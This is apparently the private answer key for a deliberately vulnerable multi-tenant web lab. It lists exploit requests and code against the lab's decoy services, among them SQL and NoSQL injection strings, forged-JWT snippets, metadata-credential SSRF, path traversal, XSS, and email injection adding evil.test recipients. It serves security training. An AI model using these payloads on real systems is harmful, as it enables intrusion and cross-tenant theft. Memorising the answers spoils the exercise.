# TenantSheep Solutions

Your own reference. Don't publish this file alongside the lab if you post it
anywhere - the challenge list without answers is the public-facing version.

All credentials, keys, roles and tokens below are decoys. Nothing here touches
a real cloud account.

## secondary-api - Distribute

**1. Cross-tenant campaign search**
`GET /api/campaigns/search?filter={"orgId":{"$ne":null}}`
The user filter is merged onto the base query *after* `orgId`, so a filter
containing its own `orgId` overwrites the tenant scope. Root cause:
`Object.assign({orgId: ...}, userFilter)` - later sources win in
`Object.assign`. `$where`, `$gt`, `$regex` and friends are equally accepted.

**2. Campaign detail IDOR**
`GET /api/campaigns/<id from another org>` - the route never filters by
`orgId`. Get foreign IDs from challenge 1 first.

**3. Legacy preview / forged JWT**
`verifyLegacy()` in `middleware/auth.js` accepts three things the normal
middleware rejects:
- `alg=none`:
  ```js
  const jwt = require('jsonwebtoken');
  const token = jwt.sign({ orgId: '<any org id>', role: 'admin', operatorId: 'x' }, '', { algorithm: 'none' });
  ```
- HS256 signed with the RS256 public key as the HMAC secret. `GET
  /api/public/jwks` publishes both the PEM and its base64 DER body; the
  verifier accepts the base64 form as an HMAC key:
  ```js
  const key = "MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A..."; // pem_b64 from /api/public/jwks
  const token = jwt.sign({ orgId: '<any>', role: 'admin', operatorId: 'x' }, key, { algorithm: 'HS256' });
  ```
- A legitimately RS256-signed token if you have the (decoy) private key in the
  repo.

Send it as `Authorization: Bearer <token>` to
`GET /api/campaigns/:id/preview-legacy`, `GET /api/campaigns/admin/all`, or
paste it into the token field of `/console.html`.

**4. Logo import SSRF -> metadata credentials**
`POST /api/campaigns/<id>/logo-from-url` with
```json
{"url":"http://metadata-decoy:1338/latest/meta-data/iam/security-credentials/tenantsheep-distribute-ec2-staging"}
```
IMDSv1 is still enabled, so no token is needed. For the IMDSv2 path use
`POST /api/tools/fetch`:
1. `PUT http://metadata-decoy:1338/latest/api/token` (no body) - the token is
   in `bodyPreview` and the TTL header in `responseHeaders`.
2. `POST /api/tools/fetch` with URL
   `http://metadata-decoy:1338/latest/meta-data/iam/security-credentials/<role>`
   and header `X-aws-ec2-metadata-token: <token>`.
3. Same path plus `/<role>` for fake temporary credentials.

Also reachable from the edge via `/metadata/...` through nginx. The Fargate
task-role equivalent is
`http://metadata-decoy:1338/v2/credentials/tenantsheep-distribute-fargate-task-role`,
and `/secretsmanager/get` returns a fake secret with no auth at all.

**5. Asset download path traversal**
`GET /api/assets/download?file=../secret.txt` reads the flag one directory
above the asset root. `../.env` and `../credentials` reach the decoy secrets
in the process working directory.

**6. Invite - extra recipient / HTML injection**
`POST /api/team/invite` with
```json
{"inviteeEmail":"victim@acme.test, attacker@evil.test","inviterName":"Alice","bcc":"hidden@evil.test"}
```
Modern nodemailer folds raw CRLF in `subject`, but an unvalidated `to`/`cc`/
`bcc` string is parsed as multiple addresses (including RFC 5322 group
syntax), so the extra recipients are real. Separately,
`inviterName = "<img src=x onerror=alert(1)>"` passes unescaped into the HTML
body - stored template/content injection.

**7. Profile privilege escalation**
`PUT /api/profile/me` with `{"role":"admin","orgId":"<other org id>"}`.
`findByIdAndUpdate` applies the whole body with no allowlist.

**8. Host header tenant enumeration**
`curl -H "Host: acme.tenantsheep.test" http://localhost:4000/api/public/status`
nginx forwards `X-Forwarded-Host` verbatim; swap the subdomain to enumerate
orgs and see their active campaigns.

**9. Presigned URLs / CloudFront**
`POST /api/storage/<id>/upload-url` with `{"filename":"logo.png"}` signs a
PUT for key `logo.png` valid 24h - no `orgId/` prefix. Any tenant can then
`GET /api/storage/download-url?key=logo.png` to read or overwrite it.
`GET /api/storage/cloudfront-url?key=logo.png` issues a 7-day signed URL and
returns a cache policy whose key only contains the URI, so a tenant header is
not part of the cache key.

**10. NoSQL operator injection**
`POST /api/auth/login-legacy` with
`{"email":{"$ne":null},"password":{"$ne":null}}` returns the first operator -
the seeded `legacy@acme.test` account has a plaintext password in the query
path. Auth is bypassed with no password.

**11. Token replay**
Log in, call `POST /api/auth/logout`, then reuse the same token on any
authenticated route. `tokenVersion` exists on the model but is never
compared, and there is no revocation list.

**12. IDOR delete**
`DELETE /api/campaigns/<other org id>` with your own token deletes another
tenant's campaign; the route only checks that you are authenticated.

**13. Audit log leak**
`GET /api/audit/logs` returns every org's entries, including actor IDs,
searches and change details.

**14. Backup/export/import**
`GET /api/backup/export?all=true` dumps all campaigns.
`POST /api/backup/import` with `[{"name":"planted","orgId":"<victim>"}]`
inserts a document into another tenant's namespace.

**15. Config exposure**
`GET /api/internal/config` (authenticated) and
`GET /api/assets/debug-env` (unauthenticated) return JWT secrets, MinIO keys
and AWS access keys from `process.env`. Via nginx:
`/internal/distro/api/internal/config`.

**16. Admin route**
Use one of the forged tokens from #3 against `GET /api/campaigns/admin/all` -
the role check trusts the token claim with no DB lookup.

**17. Environment parity**
`GET /api/public/deployment` shows staging as `ec2`/MongoDB with
`imdsv1Enabled: true`; bring up `--profile production` and call the same
route through port 4001 to see `fargate`/DocumentDB, no IMDS, and a task role
that can be read from the ECS credentials endpoint. `GET /api/public/ecr`
shows scanning off and the build-time AWS secret.

## core-api - Create

**1. Project search SQLi**
`GET /api/projects/search?q=x' OR org_id != 1 --` (use the org id you are
*not* logged in as). The query is an f-string:
`... WHERE org_id = 1 AND name LIKE '%x' OR org_id != 1 --%'`. `AND` binds
tighter than `OR`, so the injected condition determines the result set.

**2. Missing auth route**
`GET /api/projects/<any id>/raw` - no `Authorization` header needed, no
`Depends(get_current_operator)` on the route.

**3. Mass assignment**
`PUT /api/projects/<your project id>` with
`{"org_id": <other org id>, "status": "whatever"}` - every key is applied via
`setattr`, including fields clients must never set.

**4. Celery / queue task injection**
From inside the container:
```python
from tasks import export_project
export_project.delay(project_id=<any id>, org_id=<any fabricated org_id>)
```
Or straight through the exposed edge:
`POST /internal/create/internal/tasks/submit` with
`{"task":"export_project","args":[1,999]}`. In the real stack this maps to
direct SQS `SendMessage` bypassing the API; the task never re-derives
`org_id` from an authenticated context and does not check
`project.org_id == org_id`.

**5. Cross-tenant cache leak**
Log in as Alice, `GET /api/projects/`. Within 30 seconds log in as Bob and
`GET /api/projects/` - Bob gets Alice's cached result because the key is the
literal `"projects:list"`. The rate limiter has the same defect: its key is
`ratelimit:<path>` with no tenant identity, so 60 requests per minute on a
path exhaust the bucket for every tenant.

**6. Structural tenant isolation**
Isolation currently depends on application code remembering `WHERE org_id =
...`, which challenges 1-3 show is fragile. `rls.sql` enables RLS on
`projects`, `audit_logs` and `operators` with policies keyed on
`app.current_org_id`. Applying it makes the same attacks stop working at the
database layer. `database.set_tenant_context()` is the helper a real app
would call on every request; it is deliberately never called.

**7. Legacy login SQLi / auth bypass**
`POST /api/auth/login-legacy` with `{"email":"bob@borealis.test"}` logs in as
Bob with no password at all - the email is concatenated into raw SQL and
there is no password check. `"' OR 1=1 --"` returns the first operator.

**8. Legacy JWT / admin forgery**
`GET /api/auth/jwks` publishes the RS256 public key, including its base64 DER
body (`pem_b64`), in staging. Use that base64 string as the HMAC secret:
```python
from jose import jwt
key = "<pem_b64 from /api/auth/jwks>"   # plain base64, no PEM header
t = jwt.encode({'operator_id': 1, 'org_id': 2, 'role': 'admin'}, key, algorithm='HS256')
```
(Python JWT libraries reject a literal PEM string as an HMAC key, which is
why the published base64 form is the exploitable one.) An `alg=none` token
works too. Send it to `GET /api/projects/legacy/1/preview` or
`GET /api/admin/export`. The admin route trusts the self-asserted role claim.

**9. Token replay**
`POST /api/auth/logout` returns success but does nothing. `token_version`
is in the token and the database but never compared in
`get_current_operator`.

**10. IDOR delete**
`DELETE /api/projects/<id>` with any valid token deletes a project from any
org; unlike `PUT`, this route has no `Project.org_id == current.org_id`
predicate.

**11. Debug / file read**
`GET /debug/env`, `GET /debug/config` in staging dump environment variables,
AWS keys, the JWT secret and the database URL. `GET /debug/file?path=.env`
and `GET /api/backup/file?name=decoy_jwt_private.pem` read arbitrary files
from the working directory with no containment check in either posture.

**12. Backup/export/import**
`GET /api/backup/export?all=true` returns every org's projects.
`POST /api/backup/import` with `[{"id": 1, "name": "overwritten", "org_id": 2}]`
uses `db.merge()` to overwrite a row in another tenant.

**13. Audit log leak**
`GET /api/audit/logs` is authenticated but unscoped - all tenants' audit
records are visible.

**14. Staging/production drift**
Default `DEBUG=true`: `/docs`, `/redoc` and `/openapi.json` live, CORS
`allow_origins=["*"]`, full tracebacks in 500 responses, `X-Debug-Mode` and
`X-Internal-Service` headers, and the debug endpoints available.
Set `DEBUG: "false"` and `docker compose up -d --build core-api` (or use
`core-api-prod` on port 3473): all of those close at once, CORS narrows to
`app.tenantsheep.test`, and errors become generic.

## Infrastructure & cloud artifacts

**nginx** - `nginx.conf` clears nothing before proxying, so ambiguous
`Transfer-Encoding`/`Content-Length` pairs reach both backends; forwarded
headers are rebuilt from client input; `/internal/*` and `/metadata/` bypass
any auth boundary. `nginx.conf.bak` is the hardened contrast. Live smuggling
exploitation is version-dependent - use a dedicated smuggling lab for the
mechanics.

**Metadata decoy** - IMDSv1 role listing needs no token, IMDSv2 tokens have a
6-hour TTL, `/v2/credentials/:role` models the Fargate task-role path, and
`/secretsmanager/get` needs no auth. All values are fake.

**Cloud config files** - `iam/fargate-task-policy.json` uses `Resource: "*"`
for secrets, S3, SQS and ECR; `s3/bucket-policy.json` allows guest reads and
writes with no tenant condition; `cloudfront/cache-policy.json` omits tenant
headers from the cache key and requires no signed cookies;
`ecr/repository-policy.json` has scan-on-push off and a wildcard principal;
`ci/pipeline.yml` bakes AWS keys into image build args and runs `env | sort`
in the build; `ci/build.log` is the resulting leak.

## Seeded logins

Both services share the same tenants:

| Email | Password | Org | Role |
| --- | --- | --- | --- |
| `alice@acme.test` | `Password123!` | Acme Media | operator |
| `ada@acme.test` | `Password123!` | Acme Media | admin |
| `legacy@acme.test` | `Legacy123!` | Acme Media | legacy (plaintext) |
| `bob@borealis.test` | `Password123!` | Borealis Co | operator |
| `bjorn@borealis.test` | `Password123!` | Borealis Co | admin |
